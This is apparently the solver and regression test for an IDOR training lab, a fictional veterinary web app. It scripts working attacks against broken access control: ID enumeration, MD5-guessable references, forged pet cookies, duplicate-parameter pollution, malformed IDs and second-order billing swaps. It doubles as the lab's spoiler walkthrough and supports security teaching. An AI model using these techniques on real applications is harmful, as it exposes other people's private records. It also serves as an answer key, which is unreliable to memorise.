#!/usr/bin/env python3
"""Solves every challenge of the IDOR lab the intended way, over HTTP only.

    python3 labs/idor/tests/solve.py                 # all ten
    python3 labs/idor/tests/solve.py visit billing   # only these

It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import base64
import hashlib
import json
import os
import re
import secrets
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "idor"
APP = os.environ.get("IDOR_APP_URL", "http://127.0.0.1:8170")
URLS = [APP]

web = Client(APP)
ME = {}


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def account():
    """Registers a client of our own, once. Everything the solver does, it does as this client."""
    if ME:
        return ME
    username = "solver_" + secrets.token_hex(4)
    reply = web.post("/account/register", {"name": "Solver Test", "username": username, "password": secrets.token_hex(8),
                                           "pet": "Biscuit", "species": "Dog"})
    need(reply.url.endswith("/home"), "registration should end on the dashboard, not on %s" % reply.url)
    me = web.get("/api/v2/me").json()
    ME.update(username=username, client=me["client"], card=me["card"], profile=me["billing_profile"])
    ME["invoice"] = max(int(n) for n in re.findall(r'href="/invoices/(\d+)"', web.get("/invoices").text))
    ME["pet"] = int(re.search(r'href="/pets/(\d+)"', web.get("/home").text).group(1))
    return ME


def one_flag(pages, what):
    """Every sweep must turn up exactly one flag: a second one would mean two challenges share a door."""
    found = set()
    for text in pages:
        found.update(FLAG_RE.findall(text))
    need(len(found) == 1, "%s: expected exactly one flag in the sweep, found %d" % (what, len(found)))
    return found.pop()


# 1 ---------------------------------------------------------------------------------------
def invoice():
    """Invoices are numbered in a row and the page never asks whose invoice it is."""
    me = account()
    return one_flag((web.get("/invoices/%d" % n).text for n in range(1001, me["invoice"])), "invoices")


# 2 ---------------------------------------------------------------------------------------
def certificate():
    """Certificates are files named after their number: PP-<year>-0001 up to our own."""
    account()
    mine = re.search(r"/certificates/(PP-\d{4})-(\d{4})\.txt", web.get("/certificates").text)
    need(mine, "our own certificate should be listed")
    pages = (web.get("/certificates/%s-%04d.txt" % (mine.group(1), n)).text for n in range(1, int(mine.group(2))))
    return one_flag(pages, "certificates")


# 3 ---------------------------------------------------------------------------------------
def labresult():
    """The 'private reference' of a result is the MD5 of its number."""
    account()
    ref = re.search(r"/results/view\?ref=([0-9a-f]{32})", web.get("/results").text).group(1)
    number = int(re.search(r"Lab result no\. (\d+)", web.get("/results/view", {"ref": ref}).text).group(1))
    need(hashlib.md5(str(number).encode()).hexdigest() == ref, "the reference should be the MD5 of the result number")
    pages = (web.get("/results/view", {"ref": hashlib.md5(str(n).encode()).hexdigest()}).text for n in range(1, number))
    return one_flag(pages, "lab results")


# 4 ---------------------------------------------------------------------------------------
def careplan():
    """The dashboard reads the selected pet from a cookie: base64 of {"pet": N}."""
    me = account()
    need(web.post("/home/pet", {"pet": "1"}).status == 403, "picking somebody else's pet through the form should be refused")
    session = next(c.value for c in web.jar if c.name == "pp_session")

    def plan_of(pet):
        cookie = base64.b64encode(json.dumps({"pet": pet}).encode()).decode()
        return web.get("/home", headers={"Cookie": "pp_session=%s; pp_pet=%s" % (session, cookie)}).text

    return one_flag((plan_of(n) for n in range(1, me["pet"])), "care plans")


# 5 ---------------------------------------------------------------------------------------
def print_():
    """The prescription page checks the owner. The print view of the same prescription does not."""
    account()
    mine = max(int(n) for n in re.findall(r'href="/prescriptions/(\d+)"', web.get("/prescriptions").text))
    need(web.get("/prescriptions/%d" % (mine - 1)).status == 403, "somebody else's prescription page should be refused")
    need(web.get("/prescriptions/%d" % (mine + 500)).status == 404, "a prescription that does not exist should be a 404")
    existing = [n for n in range(5001, mine) if web.get("/prescriptions/%d" % n).status == 403]
    return one_flag((web.get("/prescriptions/%d/print" % n).text for n in existing), "prescriptions")


# 6 ---------------------------------------------------------------------------------------
def sitter():
    """Adding a sitter never checks whose pet it is: make yourself the sitter, then open the file."""
    me = account()
    pages = []
    for pet in range(1, me["pet"]):
        if FLAG_RE.search(web.get("/pets/%d" % pet).text):
            raise AssertionError("pet file %d opened without being its owner or sitter" % pet)
        web.post("/pets/%d/sitters" % pet, {"username": me["username"]})
        pages.append(web.get("/pets/%d" % pet).text)
    return one_flag(pages, "pet files")


# 7 ---------------------------------------------------------------------------------------
def statement():
    """The gateway reads the first `client`, the service behind it reads the last."""
    me = account()
    need(web.get("/api/v2/statement", {"client": 1}).status == 403, "another client's statement should be refused")
    pages = (web.get("/api/v2/statement?client=%d&client=%d" % (me["client"], n)).text for n in range(1, me["client"]))
    return one_flag(pages, "statements")


# 8 ---------------------------------------------------------------------------------------
def visit():
    """The owner is looked up by the text of the reference, the visit by its number: 233x has no owner."""
    account()
    mine = max(v["id"] for v in web.get("/api/v2/visits").json()["visits"])
    for spelling in ("%d", "0%d", "%%2b%d", "%d.0"):
        need(web.get("/api/v2/visits/" + spelling % (mine - 1)).status == 403, "visit %s should be refused" % spelling)
    return one_flag((web.get("/api/v2/visits/%dx" % n).text for n in range(201, mine)), "visits")


# 9 ---------------------------------------------------------------------------------------
def card():
    """Card identifiers cannot be guessed, but the front page gives the winner's away."""
    account()
    winner = Client(APP).get("/api/v2/spotlight").json()["owner"]["card"]
    need(Client(APP).get("/api/v2/cards/" + winner).status == 401, "the card API should want a session")
    return one_flag([web.get("/api/v2/cards/" + winner).text], "cards")


# 10 --------------------------------------------------------------------------------------
def billing():
    """Second order: point our account at somebody else's billing profile, then print our own invoice."""
    me = account()
    pages = []
    try:
        for profile in range(301, me["profile"]):
            page = web.get("/billing/profiles/%d" % profile)
            need(page.status in (403, 404) and not FLAG_RE.search(page.text), "profile %d should not open directly" % profile)
            if page.status == 404:
                continue
            web.post("/billing/use", {"profile_id": profile})
            pages.append(web.get("/invoices/%d/print" % me["invoice"]).text)
    finally:
        web.post("/billing/use", {"profile_id": me["profile"]})
    need(any("Harbour Lane Dog Shelter" in text and FLAG_RE.search(text) for text in pages), "the shelter's profile should carry the code")
    return one_flag(pages, "billing profiles")


CHALLENGES = [
    ("invoice", invoice), ("certificate", certificate), ("labresult", labresult), ("careplan", careplan), ("print", print_),
    ("sitter", sitter), ("statement", statement), ("visit", visit), ("card", card), ("billing", billing),
]


# What must NOT work: the doors that are meant to be shut.
def isolation():
    me = account()
    problems = []
    guest = Client(APP)
    for path in ("/invoices/1017", "/certificates", "/results/view?ref=" + hashlib.md5(b"37").hexdigest(), "/prescriptions/5023/print",
                 "/pets/12", "/billing"):
        reply = guest.get(path)
        if not reply.url.endswith("/account/login") or FLAG_RE.search(reply.text):
            problems.append("%s opens without signing in" % path)
    for path in ("/api/v2/statement?client=1", "/api/v2/visits/233x", "/api/v2/visits"):
        if guest.get(path).status != 401:
            problems.append("%s answers without a session" % path)
    for path, status in (("/invoices/1017/print", 403), ("/prescriptions/5023", 403), ("/billing/profiles/309", 403),
                         ("/api/v2/visits/233", 403), ("/api/v2/statement?client=14", 403), ("/api/v2/statement?client=14&client=%d" % me["client"], 403),
                         ("/api/v2/cards/00000000-0000-4000-8000-000000000000", 404)):
        reply = web.get(path)
        if reply.status != status or FLAG_RE.search(reply.text):
            problems.append("%s answered %d, expected %d" % (path, reply.status, status))
    if web.post("/pets/1/sitters/remove", {"client": me["client"]}).status != 403:
        problems.append("anyone can remove a sitter from somebody else's pet")
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
